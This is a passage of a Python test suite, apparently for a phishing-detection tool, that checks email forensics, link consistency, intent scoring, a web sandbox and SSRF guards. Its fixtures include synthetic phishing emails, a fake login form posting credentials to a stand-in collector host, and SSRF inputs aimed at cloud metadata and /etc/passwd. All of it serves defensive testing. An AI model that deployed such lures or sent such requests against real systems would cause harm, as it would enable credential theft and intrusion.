    phish_eml = (
        b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
        b"Subject: Action Required\r\n"
        b"Content-Type: text/html\r\n\r\n"
        b'<a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a>'
    )
    email_res = asyncio.run(parse_eml_bytes(phish_eml, enable_live_dns=False))
    dom_res = analyze_domains_and_consistency(email_result=email_res)
    assert dom_res.email_url_consistency.consistency_status == "MISMATCH_DETECTED"
    assert dom_res.email_url_consistency.anchor_text_mismatch_count == 1
    assert dom_res.email_url_consistency.brand_to_destination_mismatch is True

    legit_eml = (
        b'From: "Microsoft" <no-reply@microsoft.com>\r\n'
        b"Subject: Security summary\r\n"
        b"Content-Type: text/html\r\n\r\n"
        b'<a href="https://office.com/login">https://office.com/login</a>'
    )
    legit_parsed = asyncio.run(parse_eml_bytes(legit_eml, enable_live_dns=False))
    legit_dom = analyze_domains_and_consistency(email_result=legit_parsed)
    assert legit_dom.email_url_consistency.consistency_status == "CONSISTENT"


def test_ssrf_and_local_slm_privacy_guards():
    with pytest.raises(SecurityPolicyError):
        validate_target_url("http://127.0.0.1:8080/admin")
    with pytest.raises(SecurityPolicyError):
        validate_target_url("http://169.254.169.254/latest/meta-data/")
    with pytest.raises(SecurityPolicyError):
        validate_target_url("file:///etc/passwd")

    assert validate_local_slm_url("http://localhost:11434")
    with pytest.raises(SecurityPolicyError):
        validate_local_slm_url("https://api.openai.com/v1")
```

---

## `tests/test_email_forensics.py`

```python
from __future__ import annotations

import asyncio

import pytest

from app.schemas.common import AuthStatus
from app.services.email_forensics import parse_eml_bytes


def test_parse_phishing_eml_forensics(test_env):
    raw_eml = (
        b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
        b"Reply-To: collector@evil-harvest.ru\r\n"
        b"Return-Path: <bounce@mailer-xyz.top>\r\n"
        b"Received: from relay1.bad.net by mx.corp.local; Tue, 07 Oct 2026 10:00:00 +0000\r\n"
        b"Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
        b"Subject: Immediate account suspension within 24h\r\n"
        b"Content-Type: text/html; charset=utf-8\r\n\r\n"
        b'<p>Verify now: <a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a></p>'
    )
    res = asyncio.run(parse_eml_bytes(raw_eml, enable_live_dns=False))

    assert res.present is True
    assert res.from_info.display_name == "Microsoft Billing"
    assert res.from_info.local_part == "billing"
    assert res.from_info.domain == "secure-update365.net"
    assert res.display_name_spoofing is True
    assert res.spoofed_brand_in_display_name == "Microsoft"
    assert res.reply_to_mismatch is True
    assert res.return_path_mismatch is True
    assert res.auth.spf == AuthStatus.FAIL
    assert res.auth.dkim == AuthStatus.FAIL
    assert res.auth.dmarc == AuthStatus.FAIL
    assert len(res.received_hops) == 1
    assert len(res.extracted_links) == 1
    assert res.extracted_links[0].anchor_href_mismatch is True
    assert res.latency_ms <= 50.0


def test_missing_auth_headers_marked_undefined(test_env):
    raw_eml = (
        b"From: user@legacy-domain.org\r\n"
        b"Subject: Legacy notice\r\n"
        b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
        b"Hello, please review the attached memo."
    )
    res = asyncio.run(parse_eml_bytes(raw_eml, enable_live_dns=False))
    assert res.auth.spf == AuthStatus.UNDEFINED
    assert res.auth.dkim == AuthStatus.UNDEFINED
    assert res.auth.dmarc == AuthStatus.UNDEFINED


def test_executable_attachment_flagged_out_of_scope(test_env):
    raw_eml = (
        b"From: sender@example.com\r\n"
        b"Subject: Invoice\r\n"
        b"MIME-Version: 1.0\r\n"
        b'Content-Type: multipart/mixed; boundary="BOUNDARY"\r\n\r\n'
        b"--BOUNDARY\r\n"
        b"Content-Type: text/plain\r\n\r\nSee attachment.\r\n"
        b"--BOUNDARY\r\n"
        b'Content-Type: application/octet-stream; name="invoice_scan.exe"\r\n'
        b'Content-Disposition: attachment; filename="invoice_scan.exe"\r\n\r\n'
        b"MZ_FAKE_BINARY_PAYLOAD\r\n"
        b"--BOUNDARY--\r\n"
    )
    res = asyncio.run(parse_eml_bytes(raw_eml, enable_live_dns=False))
    assert res.out_of_scope_executable_attachments == ["invoice_scan.exe"]
    assert res.attachments[0].is_executable_out_of_scope is True


def test_malformed_eml_rejected(test_env):
    with pytest.raises(ValueError):
        asyncio.run(parse_eml_bytes(b"   ", enable_live_dns=False))
```

---

## `tests/test_fusion_and_story.py`

```python
from __future__ import annotations

import asyncio

from app.schemas.common import AuthStatus, SeverityLevel
from app.schemas.domain import DomainAnalysisResult
from app.schemas.email import AuthEvaluation, EmailForensicsResult
from app.schemas.nlp import NLPIntentResult
from app.schemas.vision import VisionAnalysisResult
from app.schemas.web import WebSandboxResult
from app.services.domain_analyzer import analyze_domains_and_consistency
from app.services.email_forensics import parse_eml_bytes
from app.services.nlp_engine import get_nlp_engine
from app.services.slm_story import generate_attack_story
from app.services.threat_fusion import fuse_multimodal_evidence
from app.services.vision_engine import get_vision_engine
from app.services.web_sandbox import run_web_sandbox
from tests.test_web_and_vision import _make_synthetic_login_png


def test_corroborated_multimodal_phishing_scores_critical_and_builds_story(test_env):
    raw_eml = (
        b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
        b"Reply-To: actor@collector-node.ru\r\n"
        b"Authentication-Results: mx.corp.local; spf=fail; dkim=fail; dmarc=fail\r\n"
        b"Subject: Immediate account suspension within 24h\r\n"
        b"Content-Type: text/html\r\n\r\n"
        b"<p>Immediate account suspension within 24 hours. Verify your password immediately.</p>"
        b'<a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a>'
    )
    email_res = asyncio.run(parse_eml_bytes(raw_eml, enable_live_dns=False))
    nlp_res = get_nlp_engine().analyze(email_res.subject, email_res.text_body)
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector-node.ru/steal.php" method="POST">'
        '<input type="email" name="email"/><input type="password" name="password"/>'
        "<button>Sign in</button></form></body></html>"
    )
    web_res, _ = asyncio.run(
        run_web_sandbox(
            target_url="http://login-microsoft-portal.xyz/auth.php",
            html_content=html,
            claimed_brand="Microsoft",
            enable_live_capture=False,
        )
    )
    domain_res = analyze_domains_and_consistency(email_res, "http://login-microsoft-portal.xyz/auth.php", web_res.final_url)
    vision_res = get_vision_engine().analyze(
        image_bytes=_make_synthetic_login_png(),
        landing_url=web_res.final_url,
        page_title=web_res.page_title,
        dom_has_crp=web_res.is_credential_requiring_page,
    )

    fusion = fuse_multimodal_evidence(email_res, domain_res, nlp_res, web_res, vision_res)
    assert fusion.severity == SeverityLevel.CRITICAL
    assert fusion.threat_score >= 90
    assert len(fusion.corroborated_factors) == 4

    story = asyncio.run(
        generate_attack_story(email_res, domain_res, nlp_res, web_res, vision_res, fusion, enable_slm=False)
    )
    assert len(story.stages) == 7
    assert story.privacy_guaranteed_local is True
    assert len(story.evidence_graph.nodes) >= 5
    assert len(story.evidence_graph.edges) >= 4


def test_missing_undefined_evidence_never_treated_as_proof_of_legitimacy(test_env):
    email_res = EmailForensicsResult(
        present=True,
        auth=AuthEvaluation(spf=AuthStatus.UNDEFINED, dkim=AuthStatus.UNDEFINED, dmarc=AuthStatus.UNDEFINED),
    )
    fusion = fuse_multimodal_evidence(
        email_res=email_res,
        domain_res=DomainAnalysisResult(present=False),
        nlp_res=NLPIntentResult(present=False),
        web_res=WebSandboxResult(present=True, capture_status="OFFLINE_SKIPPED"),
        vision_res=VisionAnalysisResult(present=False, vision_backend="skipped"),
    )
    assert fusion.confidence_boundary.missing_or_undefined_count >= 2
    assert fusion.confidence_boundary.evidence_completeness < 0.5
    assert "never treated as affirmative proof of legitimacy" in fusion.confidence_boundary.boundary_note
```

---

## `tests/test_nlp_engine.py`

```python
from __future__ import annotations

from app.services.nlp_engine import get_nlp_engine


def test_nlp_coercion_and_urgency_detection(test_env):
    engine = get_nlp_engine()
    res = engine.analyze(
        subject="URGENT: Immediate account suspension within 24 hours",
        body_text=(
            "Unauthorized login detected. Failure to verify your password within 24h will result "
            "in permanent account suspension. Click here to verify your credentials."
        ),
    )
    assert res.present is True
    assert res.urgency_score >= 0.70
    assert res.coercion_score >= 0.70
    assert res.credential_prompt_score >= 0.70
    assert res.overall_nlp_risk >= 0.70
    assert res.intent_label == "COERCIVE_CREDENTIAL_HARVESTING"
    assert len(res.evidence_spans) >= 3
    assert res.latency_ms <= 30.0


def test_nlp_benign_text_low_risk(test_env):
    engine = get_nlp_engine()
    res = engine.analyze(
        subject="Department Seminar Notes",
        body_text="Thank you for attending yesterday's lecture. Slides are uploaded to the portal.",
    )
    assert res.overall_nlp_risk < 0.25
    assert res.intent_label == "BENIGN_INFORMATIONAL"
```

---

## `tests/test_web_and_vision.py`

```python
from __future__ import annotations

import asyncio
import io

from PIL import Image, ImageDraw

from app.services.vision_engine import get_vision_engine
from app.services.web_sandbox import run_web_sandbox


def _make_synthetic_login_png(brand_rgb: tuple[int, int, int] = (0, 120, 212)) -> bytes:
    img = Image.new("RGB", (1280, 800), (242, 244, 247))
    draw = ImageDraw.Draw(img)
    # Login card
    draw.rectangle((380, 150, 900, 650), fill=(255, 255, 255), outline=(210, 214, 220), width=2)
    # Brand logo cluster at top of card
    draw.rectangle((480, 180, 540, 240), fill=(242, 80, 34))
    draw.rectangle((545, 180, 605, 240), fill=(127, 186, 0))
    draw.rectangle((480, 245, 540, 305), fill=(0, 164, 239))
    draw.rectangle((545, 245, 605, 305), fill=(255, 185, 0))
    # Password input box
    draw.rectangle((430, 380, 850, 440), fill=(250, 250, 250), outline=(140, 140, 140), width=2)
    # CTA submit button
    draw.rectangle((430, 490, 850, 550), fill=brand_rgb)
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def test_credential_flow_inspector_external_form_action(test_env):
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector-node.ru/steal.php" method="POST">'
        '<input type="email" name="user" placeholder="Email"/>'
        '<input type="password" name="passwd" placeholder="Password"/>'
        '<button type="submit">Sign in</button>'
        "</form></body></html>"
    )
    web_res, _ = asyncio.run(
        run_web_sandbox(
            target_url="http://login-microsoft-portal.xyz/auth.php",
            html_content=html,
            claimed_brand="Microsoft",
            enable_live_capture=False,
        )
    )
    assert web_res.capture_status == "STATIC_HTML"
    assert web_res.is_credential_requiring_page is True
    assert web_res.external_credential_submission is True
    assert "http://collector-node.ru/steal.php" in web_res.external_submission_targets
    assert web_res.forms[0].is_cross_domain_submission is True
    assert web_res.forms[0].diverges_from_brand_domain is True


def test_vision_engine_brand_mismatch_and_annotated_overlay(test_env):
    png_bytes = _make_synthetic_login_png()
    engine = get_vision_engine()
    res = engine.analyze(
        image_bytes=png_bytes,
        landing_url="http://login-microsoft-portal.xyz/auth.php",
        page_title="Microsoft 365 Sign in",
        dom_has_crp=True,
    )
    assert res.present is True
    assert res.detected_primary_brand == "Microsoft"
    assert res.detected_brand_confidence >= 0.70
    assert res.visual_crp_detected is True
    assert res.brand_domain_mismatch is True
    assert res.annotated_screenshot_id is not None
    assert res.annotated_screenshot_path is not None
```
